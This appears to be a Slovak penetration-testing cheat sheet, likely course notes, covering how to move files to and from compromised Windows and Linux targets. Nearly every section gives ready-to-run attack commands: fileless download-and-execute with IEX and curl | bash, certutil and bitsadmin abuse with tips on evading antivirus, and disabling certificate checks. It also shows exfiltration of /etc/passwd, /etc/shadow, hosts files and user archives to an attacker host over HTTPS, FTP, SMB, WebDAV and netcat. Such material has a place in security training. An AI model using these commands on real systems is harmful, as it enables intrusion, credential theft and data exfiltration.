# 06 – File Transfers

[⬅️ Späť na README](./README.md)

Prenos súborov na/z cieľa – **Windows** (PowerShell, LOLBAS, SMB, FTP, base64, WebDAV)
aj **Linux** (wget/curl, `/dev/tcp`, scp, web servery). Rýchly inline cheat-sheet pre Linux
je aj v [Exploitation & privesc](./05-exploitation-and-privesc.md#prenos-súborov).

> Veľký cheat-sheet: [HarmJ0y – file transfer gist](https://gist.github.com/HarmJ0y/bb48307ffa663256e239)

Placeholdery: `<LHOST>` = útočník (Pwnbox), `<ip>` = cieľ, `<file>` = súbor.

---

# Windows

## Download na Windows (PowerShell)

### Net.WebClient – DownloadFile

```powershell
# synchronne
(New-Object Net.WebClient).DownloadFile('<url>','<outfile>')
(New-Object Net.WebClient).DownloadFile('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1','C:\Users\Public\Downloads\PowerView.ps1')

# asynchronne (nečaká na dokončenie)
(New-Object Net.WebClient).DownloadFileAsync('<url>','<outfile>')
```

### Fileless (bez zápisu na disk) – DownloadString + IEX

```powershell
# stiahne skript do pamäte a rovno ho spustí
IEX (New-Object Net.WebClient).DownloadString('<url>')
(New-Object Net.WebClient).DownloadString('<url>') | IEX
```

### Invoke-WebRequest

```powershell
Invoke-WebRequest <url> -OutFile PowerView.ps1
```

> **Problém:** `The response content cannot be parsed because the Internet Explorer engine
> is not available ...` – IE first-launch nie je dokončený. Pridaj `-UseBasicParsing`:

```powershell
Invoke-WebRequest https://<LHOST>/PowerView.ps1 -UseBasicParsing | IEX
```

> **Problém:** `Could not establish trust relationship for the SSL/TLS secure channel`
> (self-signed cert). Vypni validáciu certu pred stiahnutím:

```powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
IEX(New-Object Net.WebClient).DownloadString('https://<LHOST>/PSUpload.ps1')
```

### Natívne Windows binárky (keď PowerShell nie je po ruke / je blokovaný)

```cmd
:: certutil – prítomný skoro všade (LOLBAS), ale AV ho často flaguje
certutil -urlcache -split -f http://<LHOST>:8000/<file> <outfile>

:: bitsadmin – legacy, tichší
bitsadmin /transfer job /download /priority high http://<LHOST>:8000/<file> C:\Windows\Temp\<file>

:: curl.exe – na Win10 1803+ / Win11 je natívne
curl http://<LHOST>:8000/<file> -o <outfile>
```

> `certutil`/`bitsadmin` sú [LOLBAS](https://lolbas-project.github.io/) – legitímne
> binárky zneužité na download. Na obídenie AV skús `curl.exe` alebo PowerShell fileless.

---

## SMB Downloads

Na útočníkovi vytvor SMB server cez Impacket, potom kopíruj z cieľa (`copy`, `move`,
`Copy-Item`, `net use`).

```bash
# útočník – jednoduchý share
sudo impacket-smbserver share -smb2support /tmp/smbshare
```

```cmd
:: cieľ – kopíruj z neautentifikovaného share
copy \\<LHOST>\share\nc.exe
```

Novšie Windows blokujú **neautentifikovaný guest prístup** → nastav user/pass na serveri
a namapuj share:

```bash
# útočník – share s prihlásením
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
```

```cmd
:: cieľ – namapuj a kopíruj
net use n: \\<LHOST>\share /user:test test
copy n:\nc.exe
```

---

## FTP Downloads

```bash
# útočník – Python3 FTP server (anonymous)
sudo python3 -m pyftpdlib --port 21
```

```powershell
# cieľ – PowerShell
(New-Object Net.WebClient).DownloadFile('ftp://<LHOST>/file.txt','C:\Users\Public\ftp-file.txt')
```

Keď na cieli nie je PowerShell, sprav command file pre `ftp` klienta (non-interaktívne):

```cmd
echo open <LHOST> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo GET file.txt >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

---

## Base64 cez PowerShell (keď binárny prenos zlyháva)

Malé súbory sa dajú prenášať ako base64 reťazec cez clipboard.

```powershell
# cieľ – zakóduj a over hash
[Convert]::ToBase64String((Get-Content -path "C:\Windows\system32\drivers\etc\hosts" -Encoding byte))
Get-FileHash "C:\Windows\system32\drivers\etc\hosts" -Algorithm MD5 | select Hash
```

```bash
# útočník – skopíruj reťazec, dekóduj a over integritu
echo "<base64>" | base64 -d > hosts
md5sum hosts        # hash musí sedieť s Get-FileHash na cieli
```

> `-Encoding byte` funguje v PowerShell 5. V PowerShell 7+ je `-Encoding Byte` zrušené –
> použi `Get-Content -AsByteStream`. Metóda je len na **malé** súbory (shell má limit na riadok).

---

## Upload z Windows na útočníka

### Python uploadserver (HTTP)

```bash
# útočník – webserver s upload endpointom
python3 -m uploadserver
```

```powershell
# cieľ – stiahni PSUpload a nahraj súbor
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')
Invoke-FileUpload -Uri http://<LHOST>:8000/upload -File C:\Windows\System32\drivers\etc\hosts
```

### Base64 web upload (cez Netcat)

```powershell
# cieľ – zakóduj a POSTni base64
$b64 = [System.Convert]::ToBase64String((Get-Content -Path 'C:\Windows\System32\drivers\etc\hosts' -Encoding Byte))
Invoke-WebRequest -Uri http://<LHOST>:8000/ -Method POST -Body $b64
```

```bash
# útočník – chyť base64 Netcatom a dekóduj
nc -lvnp 8000
echo "<base64>" | base64 -d -w 0 > hosts
```

### WebDAV

```bash
# útočník
sudo pip3 install wsgidav cheroot
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
```

```cmd
:: cieľ – pripoj sa a nahraj (DavWWWRoot je magický alias)
dir \\<LHOST>\DavWWWRoot
copy C:\Users\john\Desktop\SourceCode.zip \\<LHOST>\DavWWWRoot\
```

---

## FTP Uploads

```bash
# útočník – FTP server s právom zápisu
sudo python3 -m pyftpdlib --port 21 --write
```

```powershell
# cieľ – PowerShell upload
(New-Object Net.WebClient).UploadFile('ftp://<LHOST>/ftp-hosts','C:\Windows\System32\drivers\etc\hosts')
```

Command file pre `ftp` klienta:

```cmd
echo open <LHOST> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo PUT c:\windows\system32\drivers\etc\hosts >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

---

# Linux

Keď je cieľ **Linux**, prenos je väčšinou priamočiary (`wget`/`curl`/`scp`). Nižšie aj
„fileless" varianty a `/dev/tcp` pre prípad, že chýbajú nástroje.

## Linux – Download

```bash
# cieľ – klasika
wget http://<LHOST>:8000/<file>
curl http://<LHOST>:8000/<file> -o <file>
```

### Fileless (spusti rovno z pamäte, bez zápisu na disk)

```bash
# cieľ – stiahni a rovno vykonaj
curl https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | bash
wget -qO- https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/helloworld.py | python3
```

### Bash `/dev/tcp` (keď nie je wget ani curl)

Bash vie otvoriť TCP socket priamo – použiteľné na holých systémoch.

```bash
# cieľ – otvor spojenie na webserver útočníka (fd 3)
exec 3<>/dev/tcp/<LHOST>/80
# pošli HTTP GET
echo -e "GET /<file> HTTP/1.1\nHost: <LHOST>\n\n" >&3
# vypíš odpoveď (vrátane hlavičiek – tie potom odstrihni)
cat <&3
```

### SSH / SCP (keď máš creds alebo kľúč)

```bash
# stiahnutie z cieľa na útočníka
scp <user>@<ip>:/root/myroot.txt .
```

---

## Linux – Upload

### Python uploadserver cez HTTPS (šifrovaný prenos lootu)

```bash
# útočník – nainštaluj a priprav self-signed cert
sudo python3 -m pip install --user uploadserver
openssl req -x509 -out server.pem -keyout server.pem \
  -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
# spusti HTTPS upload server na porte 443
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
```

```bash
# cieľ – nahraj viac súborov naraz (--insecure = akceptuj self-signed cert)
curl -X POST https://<LHOST>/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' --insecure
```

### Rýchly web server na útočníkovi + stiahnutie z cieľa

Keď chceš dáta vytiahnuť z cieľa „pull" smerom (útočník serveruje, cieľ `wget`-uje),
alebo naopak spustiť server na cieli a stiahnuť si loot:

```bash
python3 -m http.server              # port 8000
python2.7 -m SimpleHTTPServer       # starší Python
php -S 0.0.0.0:8000                 # cez PHP
ruby -run -ehttpd . -p8000          # cez Ruby
```

```bash
# druhá strana si súbor stiahne
wget <ip>:8000/<file>
```

### SCP Upload

```bash
scp /etc/passwd <user>@<ip>:/home/<user>/
```
